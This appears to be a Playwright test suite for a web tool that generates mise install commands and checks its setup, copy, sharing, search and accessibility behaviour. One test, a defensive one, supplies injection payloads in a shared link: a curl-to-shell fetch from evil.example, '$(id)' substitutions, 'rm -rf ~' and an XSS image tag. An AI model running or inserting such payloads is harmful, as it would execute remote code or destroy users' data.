import AxeBuilder from '@axe-core/playwright';
import { test as base, expect } from '@playwright/test';
import { readFile } from 'node:fs/promises';
import { lists } from './small-list.mjs';

const SETTINGS = ['mise settings set minimum_release_age 3d', 'mise settings set enable_backends core,aqua,conda'];
const WINDOWS = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36';

async function serve(page, { popular, packages } = lists()) {
  await page.route('**/data/popular.json', (route) => route.fulfill({ json: popular }));
  await page.route('**/data/packages.json', (route) => route.fulfill({ json: packages }));
}

/** Every test also fails when the page reports an error or asks another address for anything. */
const test = base.extend({
  page: async ({ page, baseURL }, use) => {
    const trouble = [];
    page.on('console', (message) => message.type() === 'error' && trouble.push(message.text()));
    page.on('pageerror', (error) => trouble.push(error.message));
    page.on('request', (request) => {
      if (!request.url().startsWith(baseURL) && !request.url().startsWith('blob:')) trouble.push(`It asked for ${request.url()}`);
    });
    await serve(page);
    await use(page);
    expect(trouble).toEqual([]);
  },
});

const setup = (page) => page.getByRole('region', { name: 'Your setup' });
const tool = (page, name) => page.getByRole('button', { name, exact: false }).and(page.locator('[aria-pressed]'));
const step = (page, name) => setup(page).getByRole('region', { name, exact: true });
const linesOf = (page, name) => step(page, name).locator('code').allTextContents();
const installLines = async (page) => (await linesOf(page, /install your tools$/i)).filter((line) => !SETTINGS.includes(line));
const system = (page, name) => setup(page).getByRole('radio', { name }).check({ force: true });

async function open(page, address = './') {
  await page.goto(address);
  await expect(page.getByPlaceholder('Search 84 packages…')).toBeVisible();
}

test('choosing tools gives the commands for each system', async ({ page }) => {
  await open(page);
  await expect(setup(page)).toContainText('Pick a tool and its line appears here.');
  await tool(page, 'Node.js').click();
  await tool(page, 'Git 2.56.1').click();
  await tool(page, 'tmux').click();

  await system(page, 'Linux');
  expect(await linesOf(page, 'First, get mise')).toEqual(['curl -fsSL https://mise.run/bash | sh']);
  expect(await linesOf(page, 'Then, in a new window, install your tools')).toEqual([...SETTINGS, 'mise use -g node@26', 'mise use -g conda:git', 'mise use -g conda:tmux']);
  await setup(page).getByLabel('My shell is').selectOption('fish');
  expect(await linesOf(page, 'First, get mise')).toEqual(['curl -fsSL https://mise.run/fish | sh']);

  await system(page, 'Windows');
  await expect(step(page, 'First, get mise').locator('..')).toContainText('Paste this line into PowerShell');
  expect(await linesOf(page, 'First, get mise')).toEqual(['$env:MISE_INSTALL_SHIMS_PATH = 1; irm https://mise.run/powershell | iex']);
  expect(await installLines(page)).toEqual(['mise use -g node@26', 'mise use -g conda:git']);
  await expect(setup(page)).toContainText('tmux is not made for Windows.');

  await setup(page).getByLabel('Version of Node.js').selectOption('24');
  await expect(setup(page)).toContainText('1 known vulnerability in 24.24.0');
  await setup(page).getByRole('button', { name: 'Remove Git' }).click();
  expect(await installLines(page)).toEqual(['mise use -g node@24']);
});

test('the copy buttons copy what the page shows, and the options change it', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  const copied = () => page.evaluate(() => navigator.clipboard.readText());
  await open(page, './#tools=node@26,conda:git');
  const install = step(page, 'Then, in a new window, install your tools');
  await install.getByRole('button', { name: 'Copy' }).click();
  await expect(install.getByRole('button', { name: 'Copied' })).toBeVisible();
  expect(await copied()).toBe([...SETTINGS, 'mise use -g node@26', 'mise use -g conda:git'].join('\n'));

  await setup(page).getByLabel('Skip the 3-day wait.').check();
  expect(await linesOf(page, 'Then, in a new window, install your tools')).toEqual([...SETTINGS, 'mise use -g --minimum-release-age 0d node@26', 'mise use -g --minimum-release-age 0d conda:git']);
  await setup(page).getByLabel('Skip the 3-day wait.').uncheck();
  await setup(page).getByLabel('I already have mise.').check();
  await expect(setup(page)).not.toContainText('get mise');
  expect(await linesOf(page, 'Install your tools')).toEqual(['mise use -g --minimum-release-age 3d node@26', 'mise use -g --minimum-release-age 3d conda:git']);

  await setup(page).getByText('Update or remove the tools later').click();
  expect(await linesOf(page, 'Remove these tools')).toEqual(['mise unuse -g --yes node conda:git']);
  const [file] = await Promise.all([page.waitForEvent('download'), setup(page).getByRole('button', { name: 'download mise.toml' }).click()]);
  expect(file.suggestedFilename()).toBe('mise.toml');
  expect(await readFile(await file.path(), 'utf8')).toContain('[tools]\nnode = "26"\n"conda:git" = "latest"\n');
});

test('a kit is switched on and off as a whole, and nothing is lost by mistake', async ({ page }) => {
  await open(page);
  const chosen = () => page.locator('section:not([aria-label="Kits"]) > ul button[aria-pressed="true"]').evaluateAll((buttons) => buttons.map((button) => button.firstChild.textContent).sort());
  const kit = (name) => page.getByRole('region', { name: 'Kits' }).getByRole('button', { name });
  await kit('Web class').click();
  await expect(kit('Web class')).toHaveAttribute('aria-pressed', 'true');
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('Web class');
  await kit('Starter').click();
  expect(await chosen()).toEqual(['Docker', 'Git', 'GitHub CLI', 'Node.js', 'Python', 'pnpm']);

  // The web class needs most of these too, so they stay.
  await kit('Starter').click();
  await expect(kit('Starter')).toHaveAttribute('aria-pressed', 'false');
  expect(await chosen()).toEqual(['Git', 'GitHub CLI', 'Node.js', 'pnpm']);
  await tool(page, 'Node.js').click();
  await expect(kit('Web class')).toHaveAttribute('aria-pressed', 'false');
  await kit('Web class').click();
  await kit('Web class').click();
  expect(await chosen()).toEqual([]);
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('');

  await open(page, './#tools=node@24,conda:git&name=Mine');
  await setup(page).getByRole('button', { name: 'Remove all' }).click();
  expect(await chosen()).toEqual([]);
  await setup(page).getByRole('button', { name: 'Put 2 tools back' }).click();
  expect(await installLines(page)).toEqual(['mise use -g node@24', 'mise use -g conda:git']);
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('Mine');
});

test('the line at the bottom tells about what the mouse or the keyboard is at', async ({ page }) => {
  await open(page);
  const status = page.locator('.status');
  await expect(status).toContainText('Versions checked 1 minute ago. Red: known vulnerabilities.');
  await tool(page, /^Python 3/).hover();
  await expect(status).toContainText('2 known vulnerabilities');
  await expect(status).toContainText('Released 2 weeks ago');
  await page.getByRole('button', { name: 'Better terminal' }).hover();
  await expect(status).toContainText('ripgrep, fd');
  await page.getByRole('searchbox').focus();
  await page.mouse.move(0, 0);
  for (const name of ['Import my tools', 'Starter']) {
    await page.keyboard.press('Tab');
    await expect(page.getByRole('button', { name })).toBeFocused();
  }
  await expect(status).toContainText('Starter');
});

test('a link gives somebody on another system the same versions', async ({ page, context, browser }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await open(page);
  await page.getByRole('button', { name: 'Web class' }).click();
  await setup(page).getByLabel('Name of this setup').fill('Web 101');
  await setup(page).getByLabel('Same versions for everybody.').check();
  await setup(page).getByRole('button', { name: 'Copy link' }).click();
  const link = await page.evaluate(() => navigator.clipboard.readText());
  expect(link).toBe(page.url());
  expect(link).toContain('#tools=conda:git@2.56.1,node@26.15.1,conda:pnpm@12.30.1,conda:gh@2.108.0&name=Web+101');
  await page.reload();
  await expect(setup(page).getByLabel('Name of this setup')).toHaveValue('Web 101');
  await expect(page.getByText('You opened a setup')).toHaveCount(0);

  const other = await browser.newPage({ userAgent: WINDOWS });
  await serve(other);
  await other.goto(link);
  await expect(other.getByText('You opened a setup called “Web 101” with 4 tools.')).toBeVisible();
  await expect(setup(other).getByRole('radio', { name: 'Windows' })).toBeChecked();
  expect(await installLines(other)).toEqual(['mise use -g conda:git@2.56.1', 'mise use -g node@26.15.1', 'mise use -g conda:pnpm@12.30.1', 'mise use -g conda:gh@2.108.0']);
  await other.getByRole('button', { name: 'I have looked' }).click();
  await expect(other.getByText('You opened a setup')).toHaveCount(0);
  await setup(other).getByLabel('Same versions for everybody.').uncheck();
  expect(await installLines(other)).toEqual(['mise use -g conda:git', 'mise use -g node@26', 'mise use -g conda:pnpm', 'mise use -g conda:gh']);
  await other.close();
});

test('a link made to do harm cannot put anything into a command', async ({ page }) => {
  const evil = ['node@26;curl evil.example|sh', '$(id)', '`id`', 'npm:left-pad', 'conda:git && rm -rf ~', '--help', 'conda:made-up', 'conda:git', '<img src=x onerror=alert(1)>'];
  await open(page, `./#tools=${evil.map(encodeURIComponent).join(',')}&name=${encodeURIComponent('<b>Class</b>\u202e list')}`);
  await expect(page.getByText('You opened a setup called “<b>Class</b> list” with 2 tools.')).toBeVisible();
  await expect(page.getByText('7 entries were not a tool name and were left out.')).toBeVisible();
  await expect(setup(page)).toContainText('conda:made-up is not in the package list.');
  for (const name of ['Linux', 'macOS', 'Windows']) {
    await system(page, name);
    expect(await installLines(page)).toEqual(['mise use -g conda:git']);
  }
  await page.evaluate(() => { window.location.hash = '#tools=conda:tmux'; });
  await expect(page.getByText('You opened a setup with 1 tool.')).toBeVisible();
});

test('search finds packages, tells same names apart and guesses what was meant', async ({ page }) => {
  await open(page);
  await page.keyboard.press('/');
  const box = page.getByRole('searchbox', { name: 'Find a tool' });
  await expect(box).toBeFocused();
  const results = page.getByRole('region', { name: 'Search results' });

  await box.fill('npm');
  await expect(results.getByRole('listitem').first()).toContainText('Node.js');
  await box.fill('air');
  await expect(results.getByRole('listitem')).toHaveText([/An R formatter/, /Live reload for Go/]);
  await expect(results.getByText('From conda-forge')).toHaveCount(1);
  await expect(results.getByText('From mise')).toHaveCount(1);
  await box.fill('numpy');
  await expect(results).toContainText('Python package');
  await expect(results).toContainText('No known vulnerabilities');
  await box.fill('only-linux');
  await expect(results).toContainText('Linux only');
  await box.fill('filler-07');
  await expect(results).toContainText('Not checked for vulnerabilities');

  await box.fill('ripgerp');
  await results.getByRole('button', { name: 'ripgrep' }).click();
  await expect(box).toHaveValue('ripgrep');
  await box.fill('filler');
  await expect(results).toContainText('70 results');
  await expect(results.getByRole('listitem')).toHaveCount(30);
  await results.getByRole('button', { name: 'Show 30 more' }).click();
  await results.getByRole('button', { name: 'Show 10 more' }).click();
  await expect(results.getByRole('listitem')).toHaveCount(70);
});

test('a tool that has no version in common is named instead of promised', async ({ page }) => {
  await open(page, './#tools=conda:uneven');
  const same = setup(page).getByLabel('Same versions for everybody.');
  await expect(setup(page)).toContainText('Not for uneven: no single version is available for every system.');
  await expect(same).toBeDisabled();
  await page.getByRole('button', { name: 'Web class' }).click();
  await same.check();
  expect(await installLines(page)).toEqual(['mise use -g conda:uneven', 'mise use -g conda:git@2.56.1', 'mise use -g node@26.15.1', 'mise use -g conda:pnpm@12.30.1', 'mise use -g conda:gh@2.108.0']);
});

test('known problems and the version that repairs them are shown before anything is copied', async ({ page }) => {
  await open(page, './#tools=python');
  await setup(page).getByText('2 known vulnerabilities in 3.15.3').click();
  await expect(setup(page).getByRole('link', { name: 'CVE-2026-2222' })).toHaveAttribute('href', 'https://osv.dev/vulnerability/CVE-2026-2222');
  await expect(setup(page)).toContainText('3.15.4 repairs this.');
});

test('a list from another computer turns into a setup', async ({ page }) => {
  await open(page);
  await page.getByRole('button', { name: 'Import my tools' }).click();
  const dialog = page.getByRole('dialog', { name: 'Start from what you already have' });
  await dialog.getByRole('radio', { name: 'Windows' }).check({ force: true });
  await expect(dialog).toContainText('winget export');
  const packages = [['Git.Git', '2.55.0'], ['OpenJS.NodeJS.LTS', '24.23.0'], ['Python.Python.3.14', '3.14.2'], ['Spotify.Spotify', '1.2'], ['air', '1.0']];
  await dialog.getByRole('textbox').fill(JSON.stringify({ Sources: [{ Packages: packages.map(([PackageIdentifier, Version]) => ({ PackageIdentifier, Version })) }] }));
  await expect(dialog).toContainText('3 tools found');
  await expect(dialog).toContainText('1 package has the same name');
  await expect(dialog).toContainText('1 name is not in the list');
  await dialog.getByRole('button', { name: 'Add 3 tools' }).click();
  await expect(dialog).toHaveCount(0);
  expect(await installLines(page)).toEqual(['mise use -g conda:git', 'mise use -g node@24', 'mise use -g python@3.14']);
});

test('a list that is old or does not load is said out loud', async ({ page }) => {
  await serve(page, lists(50));
  await open(page);
  await expect(page.getByText('Versions checked 2 days ago. Newer ones may be out.')).toBeVisible();

  await page.route('**/data/packages.json', (route) => route.fulfill({ json: { format: 99 } }));
  await page.reload();
  await expect(page.getByRole('alert')).toContainText('only well-known tools are shown');
  await expect(tool(page, 'Node.js')).toBeVisible();
  await serve(page);
  await page.getByRole('button', { name: 'Try again' }).click();
  await expect(page.getByRole('alert')).toHaveCount(0);
  await page.getByRole('searchbox').fill('numpy');
  await expect(page.getByRole('region', { name: 'Search results' })).toContainText('1 result');
});

test('while the list is on its way the names are there already, and nothing untrue is said', async ({ page }) => {
  let arrive;
  const wait = new Promise((resolve) => { arrive = resolve; });
  await page.route('**/data/popular.json', async (route) => {
    await wait;
    await route.fulfill({ json: lists().popular });
  });
  await page.goto('./#tools=node@26');
  await expect(page.getByText('Protocol Buffers')).toBeVisible();
  await expect(tool(page, 'Node.js')).toHaveCount(0);
  await expect(setup(page)).toContainText('node is being looked up…');
  await expect(setup(page)).not.toContainText('can be installed');
  arrive();
  await expect(tool(page, 'Node.js')).toHaveAttribute('aria-pressed', 'true');
  expect(await installLines(page)).toEqual(['mise use -g node@26']);
});

test('the copy button stays in reach of a long setup', async ({ page }) => {
  const many = Array.from({ length: 40 }, (_, i) => `conda:filler-${String(i).padStart(2, '0')}`);
  for (const [width, height] of [[1280, 720], [390, 700]]) {
    await page.setViewportSize({ width, height });
    await open(page, `./#tools=${many.join(',')}`);
    await setup(page).getByRole('button', { name: 'Remove filler-30' }).scrollIntoViewIfNeeded();
    await expect(step(page, 'Then, in a new window, install your tools').getByRole('button', { name: 'Copy' })).toBeInViewport({ ratio: 1 });
  }
});

test('it works with a keyboard and has no accessibility faults that a checker can find', async ({ page }) => {
  const check = async () => {
    const { violations } = await new AxeBuilder({ page }).withTags(['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa']).analyze();
    expect(violations.map(({ id, nodes }) => `${id}: ${nodes.map(({ html }) => html).join(' ')}`)).toEqual([]);
  };
  await page.emulateMedia({ reducedMotion: 'reduce', colorScheme: 'light' });
  await open(page, './#tools=node@24,python,conda:tmux,conda:made-up,manual:docker,conda:numpy&name=Mixed');
  await expect(setup(page)).toContainText('conda:made-up is not in the package list');
  for (const summary of await setup(page).locator('summary').all()) await summary.press('Enter');
  for (const [name, colorScheme] of [['Windows', 'light'], ['macOS', 'dark'], ['Linux', 'light']]) {
    await page.emulateMedia({ colorScheme });
    await system(page, name);
    await check();
  }
  await page.getByRole('searchbox').fill('a');
  await expect(page.getByRole('region', { name: 'Search results' })).toBeVisible();
  await check();
  await page.getByRole('searchbox').fill('');

  const opener = page.getByRole('button', { name: 'Import my tools' });
  await opener.focus();
  await page.keyboard.press('Enter');
  await expect(page.getByRole('dialog')).toBeVisible();
  await page.getByRole('dialog').getByRole('textbox').fill('git\nair\nunknown-thing');
  await expect(page.getByRole('dialog')).toContainText('1 tool found');
  await check();
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await expect(opener).toBeFocused();
});

test('it fits on a phone', async ({ page }) => {
  await page.setViewportSize({ width: 320, height: 640 });
  await open(page, './#tools=node@26,conda:git,python,conda:tmux&name=A+very+long+name+for+a+class+that+goes+on+and+on');
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  await page.getByRole('link', { name: 'See the lines' }).click();
  await expect(setup(page).getByRole('heading', { name: 'First, get mise' })).toBeInViewport();
  await expect(page.getByRole('link', { name: 'See the lines' })).not.toBeInViewport();
});
